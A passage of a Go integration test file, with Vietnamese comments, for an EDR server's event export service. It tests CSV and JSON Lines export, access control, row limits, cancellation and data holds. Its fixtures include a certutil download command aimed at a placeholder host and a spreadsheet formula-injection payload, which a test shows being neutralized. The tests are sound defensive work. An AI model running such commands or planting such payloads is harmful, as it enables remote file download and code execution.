package integration

import (
	"context"
	"encoding/csv"
	"encoding/json"
	"errors"
	"io"
	"log/slog"
	"net"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/stretchr/testify/require"
	"google.golang.org/grpc"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/proto"
	"google.golang.org/protobuf/types/known/timestamppb"

	am "github.com/duongbui234/edr-server-go/gen/edr/internalapi/agentmanagement/v1"
	es "github.com/duongbui234/edr-server-go/gen/edr/internalapi/eventsearch/v1"
	uplinkv1 "github.com/duongbui234/edr-server-go/gen/edr/lab/uplink/v1"
	"github.com/duongbui234/edr-server-go/internal/agentmanagement"
	contract "github.com/duongbui234/edr-server-go/internal/contract/agentmanagementcontract"
	"github.com/duongbui234/edr-server-go/internal/eventread"
	"github.com/duongbui234/edr-server-go/internal/eventsearch"
	"github.com/duongbui234/edr-server-go/internal/platform/audit"
	"github.com/duongbui234/edr-server-go/internal/platform/mtls"
)

// exportLab là một kho sự kiện thật cùng Event Search có database, đủ để tạo, chạy và
// tải một lượt xuất qua các RPC công khai.
type exportLab struct {
	*scanLab
	srv *eventsearch.Server
}

// newExportLab dựng lab và xoá mọi việc xuất của bài trước: worker nhận việc cũ nhất của
// bất kỳ ai, nên bài trước để lại việc dở thì bài này chạy nhầm việc đó.
func newExportLab(t *testing.T) *exportLab {
	t.Helper()
	lab := newScanLab(t)
	_, err := eventSearchRuntimeDB.ExecContext(t.Context(), `DELETE FROM export_job`)
	require.NoError(t, err)
	recorder := audit.New("event-search", slog.New(slog.NewTextHandler(io.Discard, nil)), prometheus.NewRegistry())
	srv, err := eventsearch.NewServer(lab.httpURL, lab.searchPassword, time.Now, 5*time.Second, eventSearchRuntimeDB, recorder)
	require.NoError(t, err)
	srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(noHolds())})
	return &exportLab{scanLab: lab, srv: srv}
}

// at ghi một sự kiện tiến trình phát sinh ago trước hiện tại; edit đổi phần bài cần.
func (l *exportLab) at(t *testing.T, ago time.Duration, cmdLine string, edit ...func(*scanRow)) scanRow {
	t.Helper()
	moment := formatStoreTime(time.Now().UTC().Add(-ago))
	row := l.process(t, cmdLine, func(r *scanRow) {
		r.Time, r.ReceivedAt, r.IngestTime = moment, moment, moment
		for _, change := range edit {
			change(r)
		}
	})
	l.put(t, row)
	return row
}

// create tạo một lượt xuất 24 giờ gần nhất của actor.
func (l *exportLab) create(t *testing.T, actor *am.AdminActor, query, format string) (*es.ExportJob, error) {
	t.Helper()
	now := time.Now().Truncate(time.Millisecond) // Bộ lọc giờ chỉ nhận tới mili giây.
	out, err := l.srv.CreateExport(t.Context(), &es.CreateExportRequest{
		Actor: actor, Query: query, Format: format,
		From: timestamppb.New(now.Add(-24 * time.Hour)), To: timestamppb.New(now),
	})
	return out.GetJob(), err
}

// job trả lượt xuất id như actor thấy trong danh sách của mình.
func (l *exportLab) job(t *testing.T, actor *am.AdminActor, id string) *es.ExportJob {
	t.Helper()
	out, err := l.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: actor})
	require.NoError(t, err)
	for _, job := range out.GetItems() {
		if job.GetJobId() == id {
			return job
		}
	}
	t.Fatalf("không thấy việc %s", id)
	return nil
}

// downloadStream gom các phần của luồng DownloadExport.
type downloadStream struct {
	grpc.ServerStream
	ctx   context.Context
	parts []*es.DownloadExportResponse
}

// Context trả ctx của bài test.
func (s *downloadStream) Context() context.Context { return s.ctx }

// Send giữ một phần.
func (s *downloadStream) Send(part *es.DownloadExportResponse) error {
	s.parts = append(s.parts, part)
	return nil
}

// download tải tệp của việc id và trả nguyên nội dung.
func (l *exportLab) download(t *testing.T, actor *am.AdminActor, id string) (string, error) {
	t.Helper()
	stream := &downloadStream{ctx: t.Context()}
	if err := l.srv.DownloadExport(&es.DownloadExportRequest{Actor: actor, JobId: id}, stream); err != nil {
		require.Empty(t, stream.parts, "lỗi thì không phần nào được gửi")
		return "", err
	}
	require.NotEmpty(t, stream.parts)
	require.Equal(t, id, stream.parts[0].GetJob().GetJobId(), "phần đầu mang việc")
	var file strings.Builder
	for _, part := range stream.parts {
		require.LessOrEqual(t, len(part.GetData()), 256<<10)
		file.Write(part.GetData())
	}
	return file.String(), nil
}

// cancel huỷ hay xoá lượt xuất id dưới tên actor.
func (l *exportLab) cancel(t *testing.T, actor *am.AdminActor, id string) (*es.ExportJob, error) {
	t.Helper()
	out, err := l.srv.CancelExport(t.Context(), &es.CancelExportRequest{Actor: actor, JobId: id})
	return out.GetJob(), err
}

// fixedHolds là hàm lấy phạm vi chặn luôn trả holds.
func fixedHolds(holds *am.GetUplinkHoldsResponse) func(context.Context) (eventread.Holds, error) {
	return func(context.Context) (eventread.Holds, error) { return eventread.NewHolds(holds, time.Now()) }
}

// run cho một bản worker làm tối đa một việc.
func (l *exportLab) run(t *testing.T, opts eventsearch.ExportOptions) bool {
	t.Helper()
	if opts.Holds == nil {
		opts.Holds = fixedHolds(noHolds())
	}
	worked, err := l.srv.NewExporter(opts).RunOne(t.Context())
	require.NoError(t, err)
	return worked
}

// csvRows đọc tệp CSV, kiểm BOM rồi trả các dòng, gồm cả dòng tiêu đề.
func csvRows(t *testing.T, file string) [][]string {
	t.Helper()
	body, ok := strings.CutPrefix(file, "\ufeff")
	require.True(t, ok, "tệp CSV phải mở đầu bằng BOM")
	rows, err := csv.NewReader(strings.NewReader(body)).ReadAll()
	require.NoError(t, err)
	return rows
}

func TestExportWritesWhatTheSearchFinds(t *testing.T) {
	lab := newExportLab(t)
	heldAgent, otherGroup := uuid.NewString(), uuid.NewString()
	actor := savedActor("an", "soc_analyst")
	actor.AllGroups, actor.GroupIds = false, []string{lab.group}
	older := lab.at(t, 3*time.Hour, `certutil -urlcache -f http://vi-du/b`)
	formula := lab.at(t, 2*time.Hour, `=certutil|' /C calc'!A0`)
	newer := lab.at(t, time.Hour, "certutil -decode a b\nhai dòng")
	lab.at(t, 90*time.Minute, `notepad.exe`)                                                          // Không khớp câu.
	held := lab.at(t, 30*time.Minute, `certutil bi-chan`, func(r *scanRow) { r.AgentID = heldAgent }) // Đang bị chặn.
	lab.at(t, 20*time.Minute, `certutil nhom-khac`, func(r *scanRow) { r.GroupID = otherGroup })      // Ngoài nhóm của actor.

	const query = `process.cmd_line="*certutil*"`
	job, err := lab.create(t, actor, query, "csv")
	require.NoError(t, err)
	require.Equal(t, "queued", job.GetState())
	require.Equal(t, query, job.GetQuery())
	require.Nil(t, job.GetExpiresAt())
	require.Equal(t, 1, exportAudits(t, actor, "events.export", job.GetJobId()))
	_, err = lab.download(t, actor, job.GetJobId())
	require.Equal(t, codes.FailedPrecondition, status.Code(err), "việc chưa xong thì chưa tải được")

	// Vào kho sau lúc tạo việc: không có trong tệp dù khớp câu và nằm trong khoảng giờ.
	lab.at(t, 10*time.Minute, `certutil den-muon`, func(r *scanRow) {
		r.IngestTime = formatStoreTime(time.Now().UTC().Add(2 * time.Second))
	})

	holds := &am.GetUplinkHoldsResponse{Complete: true, Holds: []*am.UplinkHold{{
		AgentId: held.AgentID, Stream: uplinkv1.Stream_STREAM_TELEMETRY, FirstSeq: 1, LastSeq: 1_000}}}
	require.True(t, lab.run(t, eventsearch.ExportOptions{Holds: fixedHolds(holds), Batch: 2}))

	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState())
	require.EqualValues(t, 3, done.GetRowCount())
	require.WithinDuration(t, time.Now().Add(24*time.Hour), done.GetExpiresAt().AsTime(), time.Minute)

	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	rows := csvRows(t, file)
	require.Equal(t, []string{"time", "received_at", "hostname", "agent_id", "class_uid", "activity_id", "status_id",
		"severity_id", "user_name", "src_ip", "dst_ip", "process_name", "process_path", "process_cmd_line", "file_path", "event_id"}, rows[0])
	require.Len(t, rows, 4)
	var ids, commands []string
	for _, row := range rows[1:] {
		ids, commands = append(ids, row[15]), append(commands, row[13])
		require.Equal(t, "1007", row[4])
		require.Equal(t, lab.agent, row[3])
		for _, moment := range row[:2] { // Giờ theo UTC, luôn đủ mili giây để sắp theo chữ được.
			_, err := time.Parse("2006-01-02T15:04:05.000Z", moment)
			require.NoError(t, err)
		}
	}
	require.Equal(t, []string{newer.EventID, formula.EventID, older.EventID}, ids, "mới nhất trước")
	require.Equal(t, `'=certutil|' /C calc'!A0`, commands[1], "ô công thức bị chặn")
	require.Equal(t, 1, exportAudits(t, actor, "events.export_download", job.GetJobId()))
	_, err = lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	require.Equal(t, 2, exportAudits(t, actor, "events.export_download", job.GetJobId()), "mỗi lần tải một bản ghi")
}

func TestExportJSONLinesDropInternalFields(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Hour, "", func(r *scanRow) {
		r.Raw = `{"class_uid":1007,"process":{"cmd_line":"whoami","noi_bo":"khong-ra"},"seq":7,"protobuf":"AAAA"}`
	})
	lab.at(t, 2*time.Hour, "", func(r *scanRow) { r.Raw = `{"class_uid":1007,"process":{"cmd_line":"hostname"}}` })
	job, err := lab.create(t, actor, "", "jsonl")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))

	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	lines := strings.Split(strings.TrimSuffix(file, "\n"), "\n")
	require.Len(t, lines, 2)
	require.JSONEq(t, `{"class_uid":1007,"process":{"cmd_line":"whoami"}}`, lines[0])
	require.JSONEq(t, `{"class_uid":1007,"process":{"cmd_line":"hostname"}}`, lines[1])
	require.True(t, json.Valid([]byte(lines[0])))

	// Câu không khớp gì: CSV vẫn có dòng tiêu đề, JSON Lines là tệp rỗng.
	for format, lineCount := range map[string]int{"csv": 1, "jsonl": 0} {
		empty, err := lab.create(t, actor, `process.cmd_line="*khong-co*"`, format)
		require.NoError(t, err)
		require.True(t, lab.run(t, eventsearch.ExportOptions{}))
		require.Equal(t, "done", lab.job(t, actor, empty.GetJobId()).GetState())
		file, err := lab.download(t, actor, empty.GetJobId())
		require.NoError(t, err)
		require.Equal(t, lineCount, strings.Count(file, "\n"), "%s: %q", format, file)
	}
}

func TestExportRefusesWhoAndWhatItShould(t *testing.T) {
	lab := newExportLab(t)
	an, binh := savedActor("an", "soc_analyst"), savedActor("binh", "administrator")
	viewer := savedActor("xem", "read_only")
	lab.at(t, time.Hour, "whoami")

	for name, tt := range map[string]struct {
		query, format, reason string
	}{
		"định dạng lạ": {query: "", format: "xlsx"},
		"câu sai":      {query: "khong_co=1", format: "csv", reason: "EVENT_QUERY_INVALID"},
		"câu đếm":      {query: "status_id = 2 | stats count by user.name", format: "csv", reason: "EVENT_QUERY_INVALID"},
	} {
		_, err := lab.create(t, an, tt.query, tt.format)
		require.Equal(t, codes.InvalidArgument, status.Code(err), name)
		if tt.reason != "" {
			requireReason(t, err, codes.InvalidArgument, tt.reason)
		}
	}
	_, err := lab.create(t, viewer, "", "csv")
	require.Equal(t, codes.PermissionDenied, status.Code(err))
	_, err = lab.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: viewer})
	require.Equal(t, codes.PermissionDenied, status.Code(err))

	job, err := lab.create(t, an, "", "csv")
	require.NoError(t, err)
	_, err = lab.create(t, an, "", "jsonl")
	requireReason(t, err, codes.AlreadyExists, "EXPORT_IN_PROGRESS")
	// Người đã có việc đang chờ bị từ chối mà không hỏi kho: kho chết cũng trả lời được, nên
	// loạt yêu cầu dồn dập không chiếm chỗ truy vấn của lượt tìm người khác.
	noStore, err := eventsearch.NewServer("http://127.0.0.1:1", lab.searchPassword, time.Now, 5*time.Second, eventSearchRuntimeDB,
		audit.New("event-search", slog.New(slog.DiscardHandler), prometheus.NewRegistry()))
	require.NoError(t, err)
	noStore.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(noHolds())})
	now := time.Now().Truncate(time.Millisecond)
	_, err = noStore.CreateExport(t.Context(), &es.CreateExportRequest{Actor: an, Format: "csv",
		From: timestamppb.New(now.Add(-time.Hour)), To: timestamppb.New(now)})
	requireReason(t, err, codes.AlreadyExists, "EXPORT_IN_PROGRESS")
	_, err = lab.create(t, binh, "", "csv")
	require.NoError(t, err, "mỗi người một việc, không phải cả hệ thống một việc")
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))

	_, err = lab.download(t, binh, job.GetJobId())
	require.Equal(t, codes.NotFound, status.Code(err), "kể cả Administrator không tải được tệp của người khác")
	_, err = lab.download(t, an, uuid.NewString())
	require.Equal(t, codes.NotFound, status.Code(err))
	_, err = lab.download(t, viewer, job.GetJobId())
	require.Equal(t, codes.PermissionDenied, status.Code(err))

	// Quá 24 giờ: không tải được và không còn trong danh sách, kể cả trước lượt dọn.
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET expires_at = now() - interval '1 second' WHERE job_id = $1`, job.GetJobId())
	require.NoError(t, err)
	_, err = lab.download(t, an, job.GetJobId())
	require.Equal(t, codes.NotFound, status.Code(err))
	list, err := lab.srv.ListExports(t.Context(), &es.ListExportsRequest{Actor: an})
	require.NoError(t, err)
	require.Empty(t, list.GetItems())

	// Không có database thì không có xuất tệp.
	bare, err := eventsearch.NewServer(lab.httpURL, lab.searchPassword, time.Now, 5*time.Second, nil, nil)
	require.NoError(t, err)
	_, err = bare.CreateExport(t.Context(), &es.CreateExportRequest{Actor: an, Format: "csv"})
	require.Equal(t, codes.Unavailable, status.Code(err))
}

func TestExportStopsPastTheRowLimit(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	for i := range 4 {
		lab.at(t, time.Duration(i+1)*time.Minute, "x.exe")
	}
	exact, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{MaxRows: 4, Batch: 3}))
	require.Equal(t, "done", lab.job(t, actor, exact.GetJobId()).GetState(), "đúng trần thì xuất xong")

	over, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{MaxRows: 3, Batch: 2}))
	failed := lab.job(t, actor, over.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_TOO_LARGE", failed.GetReason())
	require.NotNil(t, failed.GetExpiresAt())
	require.Zero(t, exportChunks(t, over.GetJobId()), "không còn mảnh tệp nào")
	_, err = lab.download(t, actor, over.GetJobId())
	require.Equal(t, codes.FailedPrecondition, status.Code(err))
}

func TestExportWaitsAndResumesWithoutRepeating(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	var want []string
	for i := range 5 {
		want = append(want, lab.at(t, time.Duration(i+1)*time.Minute, "x.exe").EventID)
	}
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)

	// Không hỏi được phạm vi chặn: việc chờ, không đọc gì.
	broken := func(context.Context) (eventread.Holds, error) {
		return eventread.Holds{}, errors.New("Agent Management không trả lời")
	}
	// wait chạy worker và đòi nó dừng lại chờ, kèm lỗi để Run ghi log.
	wait := func(opts eventsearch.ExportOptions) {
		finished, err := lab.srv.NewExporter(opts).RunOne(t.Context())
		require.ErrorContains(t, err, "Agent Management")
		require.False(t, finished)
	}
	wait(eventsearch.ExportOptions{Holds: broken})
	retryNow(t)
	require.Equal(t, "running", lab.job(t, actor, job.GetJobId()).GetState())
	require.Zero(t, exportChunks(t, job.GetJobId()))

	// Được một lô rồi mới mất Agent Management: phần đã ghi còn, việc được trả lại.
	calls := 0
	once := func(ctx context.Context) (eventread.Holds, error) {
		if calls++; calls > 1 {
			return broken(ctx)
		}
		return fixedHolds(noHolds())(ctx)
	}
	wait(eventsearch.ExportOptions{Holds: once, Batch: 3})
	retryNow(t)
	partial := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "running", partial.GetState())
	require.Positive(t, partial.GetRowCount())
	require.Less(t, partial.GetRowCount(), int64(5))

	// Bản khác làm tiếp từ vị trí đã ghi: đủ và không lặp.
	require.True(t, lab.run(t, eventsearch.ExportOptions{Batch: 3}))
	require.Equal(t, "done", lab.job(t, actor, job.GetJobId()).GetState())
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	var got []string
	for _, row := range csvRows(t, file)[1:] {
		got = append(got, row[15])
	}
	require.Equal(t, want, got)
}

func TestExportIsDoneByOneInstanceAtATime(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	for i := range 3 {
		lab.at(t, time.Duration(i+1)*time.Minute, "x.exe")
	}
	job, err := lab.create(t, actor, "", "jsonl")
	require.NoError(t, err)

	reached, release := make(chan struct{}), make(chan struct{})
	slow := lab.srv.NewExporter(eventsearch.ExportOptions{Holds: func(ctx context.Context) (eventread.Holds, error) {
		close(reached)
		<-release
		return fixedHolds(noHolds())(ctx)
	}})
	first := make(chan error, 1)
	go func() {
		_, err := slow.RunOne(t.Context())
		first <- err
	}()
	<-reached

	require.False(t, lab.run(t, eventsearch.ExportOptions{}), "việc đang có bản giữ")
	// Bản giữ việc coi như đã chết: hạn giữ qua, bản khác nhận lại và làm xong.
	_, err = eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET claimed_until = now() - interval '1 second'`)
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	close(release) // Bản cũ tỉnh lại: nó không được ghi đè lên việc đã xong.
	require.NoError(t, <-first)

	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState())
	require.EqualValues(t, 3, done.GetRowCount())
	require.Equal(t, 1, exportChunks(t, job.GetJobId()))
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	require.Equal(t, 3, strings.Count(file, "\n"))
}

func TestExportGivesUpOnAJobThatKeepsKillingWorkers(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	abandon := func(takeovers int) { // Như một bản nhận việc rồi chết, không trả thẻ.
		_, err := eventSearchOwnerDB.ExecContext(t.Context(), `UPDATE export_job SET state = 'running', claim_id = $1,
			claimed_until = now() - interval '1 second', takeovers = $2 WHERE job_id = $3`, uuid.NewString(), takeovers, job.GetJobId())
		require.NoError(t, err)
	}
	abandon(3) // Lần nhận này là lần thứ tư.
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	failed := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "failed", failed.GetState())
	require.Equal(t, "EXPORT_UNAVAILABLE", failed.GetReason())
}

func TestExportCancelStopsAJobAndDeletesAFinishedFile(t *testing.T) {
	lab := newExportLab(t)
	actor, other := savedActor("an", "soc_analyst"), savedActor("binh", "administrator")
	for i := range 4 {
		lab.at(t, time.Duration(i+1)*time.Minute, "x.exe")
	}

	// Đang chờ: huỷ xong thì không bản nào nhận nữa.
	queued, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	_, err = lab.cancel(t, other, queued.GetJobId())
	require.Equal(t, codes.NotFound, status.Code(err), "không huỷ được việc của người khác")
	cancelled, err := lab.cancel(t, actor, queued.GetJobId())
	require.NoError(t, err)
	require.Equal(t, "cancelled", cancelled.GetState())
	require.NotNil(t, cancelled.GetExpiresAt())
	require.False(t, lab.run(t, eventsearch.ExportOptions{}))
	require.Equal(t, 1, exportAudits(t, actor, "events.export_cancel", queued.GetJobId()))
	_, err = lab.cancel(t, actor, queued.GetJobId())
	require.NoError(t, err)
	require.Equal(t, 1, exportAudits(t, actor, "events.export_cancel", queued.GetJobId()), "huỷ lại không ghi thêm")

	// Đang chạy, đã ghi một lô: huỷ thì phần đã ghi bị xoá và worker không ghi thêm.
	running, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err, "việc đã huỷ không còn tính là chưa xong")
	calls, reached, release := 0, make(chan struct{}), make(chan struct{})
	worker := lab.srv.NewExporter(eventsearch.ExportOptions{Batch: 2, Holds: func(ctx context.Context) (eventread.Holds, error) {
		if calls++; calls == 2 {
			close(reached)
			<-release
		}
		return fixedHolds(noHolds())(ctx)
	}})
	result := make(chan error, 1)
	go func() {
		_, err := worker.RunOne(t.Context())
		result <- err
	}()
	<-reached
	require.Positive(t, exportChunks(t, running.GetJobId()))
	_, err = lab.cancel(t, actor, running.GetJobId())
	require.NoError(t, err)
	close(release)
	require.NoError(t, <-result)
	require.Equal(t, "cancelled", lab.job(t, actor, running.GetJobId()).GetState())
	require.Zero(t, exportChunks(t, running.GetJobId()))

	// Đã xong: xoá tệp, không tải được nữa.
	done, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	before := lab.job(t, actor, done.GetJobId())
	removed, err := lab.cancel(t, actor, done.GetJobId())
	require.NoError(t, err)
	require.Equal(t, "cancelled", removed.GetState())
	require.Equal(t, before.GetExpiresAt().AsTime(), removed.GetExpiresAt().AsTime(), "dòng vẫn hết hạn đúng lúc cũ")
	require.Zero(t, exportChunks(t, done.GetJobId()))
	_, err = lab.download(t, actor, done.GetJobId())
	requireReason(t, err, codes.FailedPrecondition, "EXPORT_NOT_READY")
	require.Equal(t, 1, exportAudits(t, actor, "events.export_cancel", done.GetJobId()))

	_, err = lab.cancel(t, actor, uuid.NewString())
	require.Equal(t, codes.NotFound, status.Code(err))
	_, err = lab.cancel(t, savedActor("xem", "read_only"), done.GetJobId())
	require.Equal(t, codes.PermissionDenied, status.Code(err))
}

// Phạm vi bị chặn mới xuất hiện giữa lúc xuất: phần đã ghi có thể chứa dữ liệu đó, nên
// bị bỏ hết và tệp được đọc lại từ đầu.
func TestExportStartsOverWhenHoldsChangeMidway(t *testing.T) {
	lab := newExportLab(t)
	actor, heldAgent := savedActor("an", "soc_analyst"), uuid.NewString()
	held := func(r *scanRow) { r.AgentID = heldAgent }
	lab.at(t, time.Minute, "x.exe", held) // Hai sự kiện mới nhất, vào tệp ở lô đầu.
	lab.at(t, 2*time.Minute, "x.exe", held)
	want := []string{lab.at(t, 3*time.Minute, "x.exe").EventID, lab.at(t, 4*time.Minute, "x.exe").EventID}
	holds := &am.GetUplinkHoldsResponse{Complete: true, Holds: []*am.UplinkHold{{
		AgentId: heldAgent, Stream: uplinkv1.Stream_STREAM_TELEMETRY, FirstSeq: 1, LastSeq: 1_000}}}

	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	calls := 0
	require.True(t, lab.run(t, eventsearch.ExportOptions{Batch: 3, Holds: func(ctx context.Context) (eventread.Holds, error) {
		if calls++; calls == 1 {
			return fixedHolds(noHolds())(ctx)
		}
		return fixedHolds(holds)(ctx)
	}}))

	done := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "done", done.GetState())
	require.EqualValues(t, 2, done.GetRowCount())
	lab.srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(holds)})
	file, err := lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	var got []string
	for _, row := range csvRows(t, file)[1:] {
		got = append(got, row[15])
	}
	require.Equal(t, want, got)
}

// Tệp đã xong được so lại với phạm vi bị chặn lúc tải: có chặn thêm thì tệp bị xoá, để
// lần tải sau (khi đã gỡ) không trông như một tệp đúng.
func TestExportIsStaleWhenSomethingNewIsHeld(t *testing.T) {
	lab := newExportLab(t)
	actor, heldAgent := savedActor("an", "soc_analyst"), uuid.NewString()
	span := func(first, last int64) *am.GetUplinkHoldsResponse {
		return &am.GetUplinkHoldsResponse{Complete: true, Holds: []*am.UplinkHold{{
			AgentId: heldAgent, Stream: uplinkv1.Stream_STREAM_TELEMETRY, FirstSeq: first, LastSeq: last}}}
	}
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{Holds: fixedHolds(span(10, 20))}))

	// Không hỏi được phạm vi: chưa đưa tệp ra, tệp còn nguyên.
	lab.srv.ServeExports(eventsearch.ExportConfig{Holds: func(context.Context) (eventread.Holds, error) {
		return eventread.Holds{}, errors.New("Agent Management không trả lời")
	}})
	_, err = lab.download(t, actor, job.GetJobId())
	require.Equal(t, codes.Unavailable, status.Code(err))
	require.Positive(t, exportChunks(t, job.GetJobId()))

	// Thu hẹp hay gỡ bớt thì vẫn tải được.
	for _, holds := range []*am.GetUplinkHoldsResponse{span(10, 20), span(12, 18), noHolds()} {
		lab.srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(holds)})
		_, err = lab.download(t, actor, job.GetJobId())
		require.NoError(t, err)
	}
	require.Equal(t, 3, exportAudits(t, actor, "events.export_download", job.GetJobId()))

	lab.srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(span(10, 21))})
	_, err = lab.download(t, actor, job.GetJobId())
	requireReason(t, err, codes.FailedPrecondition, "EXPORT_STALE")
	stale := lab.job(t, actor, job.GetJobId())
	require.Equal(t, "failed", stale.GetState())
	require.Equal(t, "EXPORT_STALE", stale.GetReason())
	require.Zero(t, exportChunks(t, job.GetJobId()))
	require.Equal(t, 3, exportAudits(t, actor, "events.export_download", job.GetJobId()), "không gửi tệp thì không ghi đã tải")

	lab.srv.ServeExports(eventsearch.ExportConfig{Holds: fixedHolds(noHolds())})
	_, err = lab.download(t, actor, job.GetJobId())
	requireReason(t, err, codes.FailedPrecondition, "EXPORT_NOT_READY")
}

// Người bị thu hẹp nhóm Máy sau khi tạo tệp không tải được tệp cũ; danh sách nói vì sao.
func TestExportNeedsTheScopeItWasMadeWith(t *testing.T) {
	lab := newExportLab(t)
	actor := savedActor("an", "soc_analyst")
	actor.AllGroups, actor.GroupIds = false, []string{lab.group, uuid.NewString()}
	lab.at(t, time.Minute, "x.exe")
	job, err := lab.create(t, actor, "", "csv")
	require.NoError(t, err)
	require.True(t, lab.run(t, eventsearch.ExportOptions{}))
	require.Empty(t, lab.job(t, actor, job.GetJobId()).GetReason())

	narrowed := proto.Clone(actor).(*am.AdminActor)
	narrowed.GroupIds = []string{lab.group}
	_, err = lab.download(t, narrowed, job.GetJobId())
	requireReason(t, err, codes.PermissionDenied, "EXPORT_SCOPE_CHANGED")
	listed := lab.job(t, narrowed, job.GetJobId())
	require.Equal(t, "done", listed.GetState())
	require.Equal(t, "EXPORT_SCOPE_CHANGED", listed.GetReason())
	require.Positive(t, exportChunks(t, job.GetJobId()), "cấp lại nhóm thì tải được, nên tệp còn")

	_, err = lab.download(t, actor, job.GetJobId())
	require.NoError(t, err)
	wider := proto.Clone(actor).(*am.AdminActor)
	wider.AllGroups, wider.GroupIds = true, nil
	_, err = lab.download(t, wider, job.GetJobId())
	require.NoError(t, err)
}

// Xuất khi đang lọc theo nhóm Máy: tệp chỉ có nhóm đã chọn và nhóm con trong phạm vi người tạo; việc nhớ nhóm
// đã chọn để trang Tệp xuất ghi tên (LLD 9.3 mục 23.4).
func TestExportFollowsTheChosenGroup(t *testing.T) {
	lab := newExportLab(t)
	parent, child, other := uuid.NewString(), uuid.NewString(), uuid.NewString()
	for command, group := range map[string]string{"cha": parent, "con": child, "khac": other} {
		lab.at(t, time.Hour, command, func(r *scanRow) { r.GroupID = group })
	}
	missing := uuid.NewString()
	for _, tt := range []struct {
		name   string
		scope  []string // Phạm vi người tạo; rỗng là toàn bộ nhóm.
		group  string
		groups []string
		want   []string // Dòng lệnh có trong tệp.
	}{
		{"nhóm cha gồm nhóm con", nil, parent, []string{parent, child}, []string{"cha", "con"}},
		{"nhóm con ngoài phạm vi", []string{parent, other}, parent, []string{parent, child}, []string{"cha"}},
		{"không giao với phạm vi", []string{other}, parent, []string{parent, child}, nil},
		{"nhóm không có sự kiện", nil, missing, []string{missing}, nil},
		{"nhóm gốc", nil, contract.RootGroupID, nil, []string{"cha", "con", "khac"}},
		{"nhóm gốc trong phạm vi hẹp", []string{contract.RootGroupID, other}, contract.RootGroupID, nil, []string{"khac"}},
		{"không lọc", nil, "", nil, []string{"cha", "con", "khac"}},
		{"2.000 nhóm", nil, child, manyGroups(child), []string{"con"}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			actor := savedActor("an", "soc_analyst")
			actor.AllGroups, actor.GroupIds = len(tt.scope) == 0, tt.scope
			created, err := lab.srv.CreateExport(t.Context(), &es.CreateExportRequest{Actor: actor, Format: "csv", GroupId: tt.group, GroupIds: tt.groups})
			require.NoError(t, err)
			id := created.GetJob().GetJobId()
			require.Equal(t, tt.group, created.GetJob().GetGroupId())
			require.True(t, lab.run(t, eventsearch.ExportOptions{}))
			job := lab.job(t, actor, id)
			require.Equal(t, "done", job.GetState())
			require.Equal(t, tt.group, job.GetGroupId())
			require.Empty(t, job.GetReason(), "người tạo vẫn đủ phạm vi để tải")
			file, err := lab.download(t, actor, id)
			require.NoError(t, err)
			var commands []string
			for _, row := range csvRows(t, file)[1:] {
				commands = append(commands, row[13])
			}
			require.ElementsMatch(t, tt.want, commands)

			var audited string
			require.NoError(t, eventSearchOwnerDB.QueryRowContext(t.Context(), `
				SELECT COALESCE(details->>'group_id', '') FROM audit_events WHERE action = 'events.export' AND object_id = $1`, id).Scan(&audited))
			require.Equal(t, tt.group, audited)
		})
	}

	// Yêu cầu lệch phải ra lỗi và không tạo việc nào: bỏ qua thì tệp có dữ liệu của mọi nhóm.
	for name, req := range map[string]*es.CreateExportRequest{
		"thiếu danh sách":        {GroupId: parent},
		"thiếu nhóm đã chọn":     {GroupIds: []string{parent}},
		"danh sách sai khuôn":    {GroupId: parent, GroupIds: []string{"Kế toán"}},
		"nhóm đã chọn sai khuôn": {GroupId: "Kế toán", GroupIds: []string{parent}},
	} {
